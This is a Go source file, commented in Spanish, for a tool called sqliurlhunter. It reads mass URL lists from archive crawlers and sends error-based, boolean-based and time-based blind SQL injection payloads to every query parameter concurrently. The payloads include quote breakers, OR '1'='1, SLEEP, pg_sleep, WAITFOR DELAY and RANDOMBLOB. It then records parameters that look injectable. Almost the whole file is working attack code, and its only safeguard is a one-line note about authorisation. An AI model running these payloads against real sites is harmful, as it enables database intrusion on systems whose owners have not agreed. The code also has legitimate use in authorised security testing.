// sqliurlhunter.go
//
// Herramienta para detectar candidatos a inyección SQL en parámetros de URLs,
// pensada para trabajar sobre listas masivas de URLs (gau, waybackurls, hakrawler, etc).
//
// Estrategia de detección:
//   1. Error-based: se inyecta un payload "ruidoso" (comilla simple + variantes) en cada
//      parámetro y se busca, en el cuerpo de la respuesta, alguna firma de error SQL
//      conocida (MySQL, PostgreSQL, MSSQL, Oracle, SQLite, etc).
//   2. Boolean-based (diferencial): se compara el tamaño/código de respuesta entre un
//      payload "TRUE" (ej: ' OR '1'='1) y un payload "FALSE" (ej: ' OR '1'='2) para el
//      mismo parámetro. Una diferencia significativa de tamaño o status sugiere que el
//      parámetro afecta la lógica de la consulta.
//
// Uso:
//   go build -o sqliurlhunter sqliurlhunter.go
//   ./sqliurlhunter -l urls.txt -c 30 -t 10 -o hallazgos.txt
//
// Flags:
//   -l   archivo con URLs (una por línea) — salida típica de gau/waybackurls
//   -c   concurrencia (goroutines en paralelo)                 default 20
//   -t   timeout por request en segundos                       default 10
//   -o   archivo de salida para hallazgos                      default sqli_hallazgos.txt
//   -ua  User-Agent custom (opcional)
//   -delay-ms   pausa entre requests de una misma URL (ms)     default 150
//
// IMPORTANTE: usar solo contra objetivos para los que tengas autorización explícita.

package main

import (
	"bufio"
	"flag"
	"fmt"
	"io"
	"log"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"sync"
	"time"
)

// ---------- Firmas de error SQL conocidas ----------

var errorSignatures = []*regexp.Regexp{
	// MySQL
	regexp.MustCompile(`(?i)you have an error in your sql syntax`),
	regexp.MustCompile(`(?i)warning: mysql`),
	regexp.MustCompile(`(?i)mysql_fetch_array\(\)`),
	regexp.MustCompile(`(?i)mysqli?_query\(\)`),
	regexp.MustCompile(`(?i)unknown column '.+' in`),
	// PostgreSQL
	regexp.MustCompile(`(?i)pg_query\(\)`),
	regexp.MustCompile(`(?i)postgresql.*error`),
	regexp.MustCompile(`(?i)unterminated quoted string`),
	// MSSQL
	regexp.MustCompile(`(?i)microsoft sql server`),
	regexp.MustCompile(`(?i)unclosed quotation mark after the character string`),
	regexp.MustCompile(`(?i)incorrect syntax near`),
	regexp.MustCompile(`(?i)system\.data\.sqlclient`),
	// Oracle
	regexp.MustCompile(`(?i)ora-\d{5}`),
	regexp.MustCompile(`(?i)oracle error`),
	// SQLite
	regexp.MustCompile(`(?i)sqlite3?::?.*error`),
	regexp.MustCompile(`(?i)sqlite_error`),
	// Genéricas / ORMs
	regexp.MustCompile(`(?i)sql syntax.*error`),
	regexp.MustCompile(`(?i)syntax error at or near`),
	regexp.MustCompile(`(?i)odbc (sql )?drivers? error`),
	regexp.MustCompile(`(?i)jdbc.*exception`),
}

// ---------- Payloads ----------

var errorPayloads = []string{
	`'`,
	`"`,
	`')`,
	`";`,
	`' OR '1'='1`,
	`" OR "1"="1`,
}

const boolTruePayload = `' OR '1'='1`
const boolFalsePayload = `' OR '1'='2`

// Payloads time-based blind. Cada entrada trae dos variantes de delay (ej. 5 y 20
// segundos) para poder CONFIRMAR: si el baseline ya responde lento por su cuenta,
// un solo payload de 5s puede dar falso positivo; si ambos delays (5s y 20s)
// escalan la latencia de forma proporcional, es mucho más confiable.
type timePayload struct {
	dbms string
	tmpl string // %d se reemplaza por los segundos
}

var timePayloads = []timePayload{
	{"MySQL", `' AND SLEEP(%d)-- -`},
	{"MySQL", `" AND SLEEP(%d)-- -`},
	{"PostgreSQL", `'; SELECT pg_sleep(%d)-- -`},
	{"MSSQL", `'; WAITFOR DELAY '0:0:%d'-- -`},
	{"SQLite", `' AND (SELECT 1 FROM (SELECT(RANDOMBLOB(%d000000000)))x)-- -`}, // carga pesada en vez de sleep real
}

// ---------- Estructuras ----------

type target struct {
	rawURL string
	param  string
}

type finding struct {
	method   string // "error-based" | "boolean-based"
	url      string
	param    string
	payload  string
	evidence string
}

// ---------- Flags globales ----------

var (
	flagList      string
	flagConc      int
	flagTimeout   int
	flagOut       string
	flagUA        string
	flagDelayMs   int
	flagTimeShort int
	flagTimeLong  int
	flagNoTime    bool

	httpClient *http.Client
)

func main() {
	flag.StringVar(&flagList, "l", "", "archivo con URLs (una por línea)")
	flag.IntVar(&flagConc, "c", 20, "concurrencia")
	flag.IntVar(&flagTimeout, "t", 10, "timeout por request (segundos)")
	flag.StringVar(&flagOut, "o", "sqli_hallazgos.txt", "archivo de salida")
	flag.StringVar(&flagUA, "ua", "Mozilla/5.0 (compatible; sqliurlhunter/1.0)", "User-Agent")
	flag.IntVar(&flagDelayMs, "delay-ms", 150, "pausa entre requests de una misma URL (ms)")
	flag.IntVar(&flagTimeShort, "time-short", 5, "segundos de delay corto para confirmar time-based (0 = desactivar)")
	flag.IntVar(&flagTimeLong, "time-long", 20, "segundos de delay largo para confirmar time-based")
	flag.BoolVar(&flagNoTime, "no-time", false, "desactivar por completo las pruebas time-based")
	flag.Parse()

	if flagList == "" {
		log.Fatal("uso: sqliurlhunter -l urls.txt [-c 20] [-t 10] [-o hallazgos.txt]")
	}

	// El timeout del cliente debe cubrir el delay largo + margen, si no
	// las respuestas lentas se cortan antes de poder medirlas.
	effTimeout := flagTimeout
	if !flagNoTime && flagTimeLong+5 > effTimeout {
		effTimeout = flagTimeLong + 5
	}

	httpClient = &http.Client{
		Timeout: time.Duration(effTimeout) * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse // no seguir redirects, para no perder el parámetro
		},
	}

	urls, err := readLines(flagList)
	if err != nil {
		log.Fatalf("no pude leer %s: %v", flagList, err)
	}
	fmt.Printf("[*] %d URLs cargadas\n", len(urls))

	targets := buildTargets(urls)
	fmt.Printf("[*] %d combinaciones URL+parámetro a probar\n", len(targets))

	outFile, err := os.Create(flagOut)
	if err != nil {
		log.Fatalf("no pude crear %s: %v", flagOut, err)
	}
	defer outFile.Close()
	outMu := &sync.Mutex{}

	jobs := make(chan target, len(targets))
	var wg sync.WaitGroup
	var foundCount int
	var foundMu sync.Mutex

	for i := 0; i < flagConc; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range jobs {
				fs := testTarget(t)
				for _, f := range fs {
					foundMu.Lock()
					foundCount++
					foundMu.Unlock()
					line := fmt.Sprintf("[%s] %s | param=%s | payload=%s | evidencia=%s\n",
						f.method, f.url, f.param, f.payload, truncate(f.evidence, 120))
					fmt.Print(line)
					outMu.Lock()
					outFile.WriteString(line)
					outMu.Unlock()
				}
			}
		}()
	}

	for _, t := range targets {
		jobs <- t
	}
	close(jobs)
	wg.Wait()

	fmt.Printf("\n[*] Listo. %d hallazgos guardados en %s\n", foundCount, flagOut)
}

// buildTargets expande cada URL con query string en (url, parámetro) individuales.
func buildTargets(urls []string) []target {
	seen := map[string]bool{}
	var out []target
	for _, raw := range urls {
		raw = strings.TrimSpace(raw)
		if raw == "" {
			continue
		}
		u, err := url.Parse(raw)
		if err != nil || u.RawQuery == "" {
			continue
		}
		q := u.Query()
		for param := range q {
			key := raw + "#" + param
			if seen[key] {
				continue
			}
			seen[key] = true
			out = append(out, target{rawURL: raw, param: param})
		}
	}
	return out
}

// testTarget prueba error-based y boolean-based sobre un único parámetro.
func testTarget(t target) []finding {
	var findings []finding

	// --- 1. Error-based ---
	for _, payload := range errorPayloads {
		body, status, err := fetchWithParam(t.rawURL, t.param, payload)
		if err != nil {
			continue
		}
		if status >= 500 {
			// Un 500 tras inyectar es señal fuerte por sí sola.
			findings = append(findings, finding{
				method: "error-based", url: t.rawURL, param: t.param,
				payload: payload, evidence: fmt.Sprintf("HTTP status %d", status),
			})
			break
		}
		if sig := matchErrorSignature(body); sig != "" {
			findings = append(findings, finding{
				method: "error-based", url: t.rawURL, param: t.param,
				payload: payload, evidence: sig,
			})
			break // un hallazgo por parámetro basta para error-based
		}
		time.Sleep(time.Duration(flagDelayMs) * time.Millisecond)
	}

	// --- 2. Boolean-based diferencial ---
	bodyTrue, statusTrue, errTrue := fetchWithParam(t.rawURL, t.param, boolTruePayload)
	time.Sleep(time.Duration(flagDelayMs) * time.Millisecond)
	bodyFalse, statusFalse, errFalse := fetchWithParam(t.rawURL, t.param, boolFalsePayload)

	if errTrue == nil && errFalse == nil {
		if statusTrue != statusFalse {
			findings = append(findings, finding{
				method: "boolean-based", url: t.rawURL, param: t.param,
				payload:  boolTruePayload + " / " + boolFalsePayload,
				evidence: fmt.Sprintf("status distinto: TRUE=%d FALSE=%d", statusTrue, statusFalse),
			})
		} else if sizeDiffRatio(len(bodyTrue), len(bodyFalse)) > 0.15 {
			findings = append(findings, finding{
				method: "boolean-based", url: t.rawURL, param: t.param,
				payload: boolTruePayload + " / " + boolFalsePayload,
				evidence: fmt.Sprintf("diferencia de tamaño: TRUE=%d bytes FALSE=%d bytes",
					len(bodyTrue), len(bodyFalse)),
			})
		}
	}

	// --- 3. Time-based blind, con confirmación en dos pasos ---
	if !flagNoTime && flagTimeShort > 0 {
		if f := testTimeBased(t); f != nil {
			findings = append(findings, *f)
		}
	}

	return findings
}

// testTimeBased mide un baseline (sin payload) y luego dos payloads con delays
// distintos (ej. 5s y 20s). Solo reporta si AMBOS delays retrasan la respuesta
// de forma proporcional respecto al baseline — esto filtra falsos positivos por
// jitter de red o endpoints que ya son lentos de por sí.
func testTimeBased(t target) *finding {
	baseline, _, err := timedFetch(t.rawURL, t.param, "")
	if err != nil {
		return nil
	}

	for _, tp := range timePayloads {
		shortPayload := fmt.Sprintf(tp.tmpl, flagTimeShort)
		longPayload := fmt.Sprintf(tp.tmpl, flagTimeLong)

		shortDur, _, errShort := timedFetch(t.rawURL, t.param, shortPayload)
		if errShort != nil {
			continue
		}
		time.Sleep(time.Duration(flagDelayMs) * time.Millisecond)

		longDur, _, errLong := timedFetch(t.rawURL, t.param, longPayload)
		if errLong != nil {
			continue
		}

		shortExtra := shortDur - baseline
		longExtra := longDur - baseline

		// Umbral: el delay corto debe acercarse a flagTimeShort segundos extra,
		// y el delay largo debe ser claramente mayor que el corto (escala con
		// el payload, no es casualidad).
		shortOK := shortExtra >= time.Duration(flagTimeShort)*800*time.Millisecond
		longOK := longExtra >= time.Duration(flagTimeLong)*800*time.Millisecond
		scales := longExtra > shortExtra+time.Duration(flagTimeShort)*500*time.Millisecond

		if shortOK && longOK && scales {
			return &finding{
				method:  "time-based (" + tp.dbms + ")",
				url:     t.rawURL,
				param:   t.param,
				payload: fmt.Sprintf("%s  /  %s", shortPayload, longPayload),
				evidence: fmt.Sprintf("baseline=%v  delay_corto(+%ds)=%v  delay_largo(+%ds)=%v",
					baseline.Round(time.Millisecond), flagTimeShort, shortDur.Round(time.Millisecond),
					flagTimeLong, longDur.Round(time.Millisecond)),
			}
		}
		time.Sleep(time.Duration(flagDelayMs) * time.Millisecond)
	}
	return nil
}

// timedFetch mide cuánto tarda la respuesta a un payload dado.
func timedFetch(rawURL, param, payload string) (time.Duration, int, error) {
	start := time.Now()
	_, status, err := fetchWithParam(rawURL, param, payload)
	return time.Since(start), status, err
}

// fetchWithParam reemplaza el valor de 'param' por 'payload' (concatenado al valor
// original, para no romper el formato esperado por la app) y hace la request.
func fetchWithParam(rawURL, param, payload string) (body string, status int, err error) {
	u, err := url.Parse(rawURL)
	if err != nil {
		return "", 0, err
	}
	q := u.Query()
	original := q.Get(param)
	q.Set(param, original+payload)
	u.RawQuery = q.Encode()

	req, err := http.NewRequest(http.MethodGet, u.String(), nil)
	if err != nil {
		return "", 0, err
	}
	req.Header.Set("User-Agent", flagUA)

	resp, err := httpClient.Do(req)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()

	b, err := io.ReadAll(io.LimitReader(resp.Body, 2<<20)) // tope de 2MB por respuesta
	if err != nil {
		return "", resp.StatusCode, err
	}
	return string(b), resp.StatusCode, nil
}

func matchErrorSignature(body string) string {
	for _, re := range errorSignatures {
		if loc := re.FindString(body); loc != "" {
			return loc
		}
	}
	return ""
}

func sizeDiffRatio(a, b int) float64 {
	if a == 0 && b == 0 {
		return 0
	}
	max := a
	if b > max {
		max = b
	}
	diff := a - b
	if diff < 0 {
		diff = -diff
	}
	return float64(diff) / float64(max)
}

func readLines(path string) ([]string, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	var lines []string
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 1024*1024), 1024*1024)
	for sc.Scan() {
		lines = append(lines, sc.Text())
	}
	return lines, sc.Err()
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}
